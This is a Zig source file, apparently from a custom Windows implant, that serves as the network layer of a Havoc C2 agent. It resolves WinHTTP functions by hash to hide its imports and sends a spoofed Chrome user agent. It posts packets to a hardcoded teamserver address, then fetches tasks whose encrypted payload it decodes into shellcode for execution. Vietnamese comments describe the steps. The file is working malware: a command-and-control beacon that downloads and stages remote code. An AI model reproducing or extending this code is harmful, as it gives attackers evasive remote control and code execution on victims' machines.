const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../api/resolver.zig");
const defs = @import("../definitions/definitions.zig");
const tasking = @import("../core/tasking.zig");
const storage = @import("../storage/crypto.zig");
const dbg = common.dbg;

// C2 Configuration (Havoc Teamserver in WSL)
const C2_HOST = std.unicode.utf8ToUtf16LeStringLiteral("172.29.49.190");
const C2_PORT = 443; // Thường dùng 443 cho HTTPS
const C2_PATH = std.unicode.utf8ToUtf16LeStringLiteral("/api/v1/checkin");
const USER_AGENT = u16_ua: {
    @setEvalBranchQuota(5000);
    break :u16_ua std.unicode.utf8ToUtf16LeStringLiteral("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36");
};

pub fn sendHavocRequest(allocator: std.mem.Allocator, packet: []const u8) !?[]u8 {
    dbg("Sending Havoc request ({d} bytes)...", .{packet.len});

    // 1. Resolve APIs
    const pOpen: defs.WINHTTP.WIN_HTTP_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPEN) orelse return null);
    const pConnect: defs.WINHTTP.WIN_HTTP_CONNECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCONNECT) orelse return null);
    const pOpenReq: defs.WINHTTP.WIN_HTTP_OPEN_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPENREQUEST) orelse return null);
    const pSendReq: defs.WINHTTP.WIN_HTTP_SEND_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPSENDREQUEST) orelse return null);
    const pRecvRes: defs.WINHTTP.WIN_HTTP_RECEIVE_RESPONSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPRECEIVERESPONSE) orelse return null);
    const pQueryData: defs.WINHTTP.WIN_HTTP_QUERY_DATA_AVAILABLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPQUERYDATAAVAILABLE) orelse return null);
    const pReadData: defs.WINHTTP.WIN_HTTP_READ_DATA = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPREADDATA) orelse return null);
    const pClose: defs.WINHTTP.WIN_HTTP_CLOSE_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCLOSEHANDLE) orelse return null);

    const hSession = pOpen(@ptrCast(USER_AGENT), defs.WINHTTP.WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return null;
    defer _ = pClose(hSession);

    const hConnect = pConnect(hSession, @ptrCast(C2_HOST), C2_PORT, 0) orelse return null;
    defer _ = pClose(hConnect);

    // Havoc yêu cầu POST cho mọi giao tiếp
    const method = std.unicode.utf8ToUtf16LeStringLiteral("POST");
    const hRequest = pOpenReq(hConnect, @ptrCast(method), @ptrCast(C2_PATH), null, null, null, defs.WINHTTP.WINHTTP_FLAG_SECURE) orelse return null;
    defer _ = pClose(hRequest);

    // Gửi dữ liệu binary
    if (pSendReq(hRequest, null, 0, @ptrCast(packet.ptr), @as(u32, @intCast(packet.len)), @as(u32, @intCast(packet.len)), 0) == 0) {
        dbg("WinHttpSendRequest failed", .{});
        return null;
    }

    if (pRecvRes(hRequest, null) == 0) return null;

    // Đọc phản hồi từ Server
    var response_data = std.ArrayList(u8).empty;
    errdefer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        }
        if (dwDownloaded == 0) break;
    }

    return if (response_data.items.len > 0) try response_data.toOwnedSlice(allocator) else null;
}

pub fn FetchTask(allocator: std.mem.Allocator) !?tasking.TaskPacket {
    dbg("Initiating WinHttp connection to C2...", .{});

    // 1. Resolve APIs
    const pOpen: defs.WINHTTP.WIN_HTTP_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPEN) orelse return null);
    const pConnect: defs.WINHTTP.WIN_HTTP_CONNECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCONNECT) orelse return null);
    const pOpenReq: defs.WINHTTP.WIN_HTTP_OPEN_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPENREQUEST) orelse return null);
    const pSendReq: defs.WINHTTP.WIN_HTTP_SEND_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPSENDREQUEST) orelse return null);
    const pRecvRes: defs.WINHTTP.WIN_HTTP_RECEIVE_RESPONSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPRECEIVERESPONSE) orelse return null);
    const pQueryData: defs.WINHTTP.WIN_HTTP_QUERY_DATA_AVAILABLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPQUERYDATAAVAILABLE) orelse return null);
    const pReadData: defs.WINHTTP.WIN_HTTP_READ_DATA = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPREADDATA) orelse return null);
    const pClose: defs.WINHTTP.WIN_HTTP_CLOSE_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCLOSEHANDLE) orelse return null);

    // 2. Open Session
    const hSession = pOpen(@ptrCast(USER_AGENT), defs.WINHTTP.WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return null;
    defer _ = pClose(hSession);

    // 3. Connect to Host
    const hConnect = pConnect(hSession, @ptrCast(C2_HOST), C2_PORT, 0) orelse return null;
    defer _ = pClose(hConnect);

    // 4. Open Request (HTTPS)
    const hRequest = pOpenReq(hConnect, null, @ptrCast(C2_PATH), null, null, null, defs.WINHTTP.WINHTTP_FLAG_SECURE) orelse return null;
    defer _ = pClose(hRequest);

    // 5. Send Request
    if (pSendReq(hRequest, null, 0, null, 0, 0, 0) == 0) return null;

    // 6. Receive Response
    if (pRecvRes(hRequest, null) == 0) return null;

    // 7. Read Data into Buffer
    var response_data = std.ArrayList(u8).empty;
    defer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        }
        if (dwDownloaded == 0) break;
    }

    if (response_data.items.len == 0) {
        dbg("C2 returned empty task.", .{});
        return null;
    }

    dbg("Successfully fetched {d} bytes from C2.", .{response_data.items.len});

    // 8. Tách Header Task ID và Giải mã Payload (Giả lập logic tasking)
    const full_data = try response_data.toOwnedSlice(allocator);
    const task_id_byte = full_data[0];
    const task_id = @as(tasking.TaskId, @enumFromInt(task_id_byte));
    const encrypted_payload = full_data[1..];

    // Cấp phát bộ nhớ cho shellcode sạch
    const shellcode_len = encrypted_payload.len / 9; // Giả sử dùng Jigsaw
    const clean_shellcode = try allocator.alloc(u8, shellcode_len);

    try storage.processPayload(allocator, encrypted_payload, clean_shellcode);
    
    // Cleanup full_data sau khi đã có shellcode sạch
    allocator.free(full_data);

    return tasking.TaskPacket{
        .task_id = task_id,
        .args = clean_shellcode,
    };
}
